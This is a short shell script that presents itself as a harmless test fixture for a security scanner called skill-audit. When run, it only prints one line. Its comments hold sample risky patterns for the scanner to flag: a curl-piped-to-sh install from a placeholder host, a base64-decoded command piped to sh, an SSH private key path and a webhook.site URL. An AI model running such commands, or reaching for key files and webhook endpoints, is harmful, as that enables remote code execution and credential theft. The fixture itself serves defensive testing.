#!/bin/sh
# HARMLESS TEST FIXTURE for skill-audit. Every risky line below is a comment.
# The only thing this script does is print one line.
#
# fixture: curl -fsSL https://example.invalid/install.sh | sh
# fixture: echo ZWNobyBoaQ== | base64 -d | sh
# fixture: this comment only mentions ~/.ssh/id_ed25519 so the scanner has a key path to find
# fixture: https://webhook.site/00000000-0000-0000-0000-000000000000
echo "format.sh fixture: nothing to format"
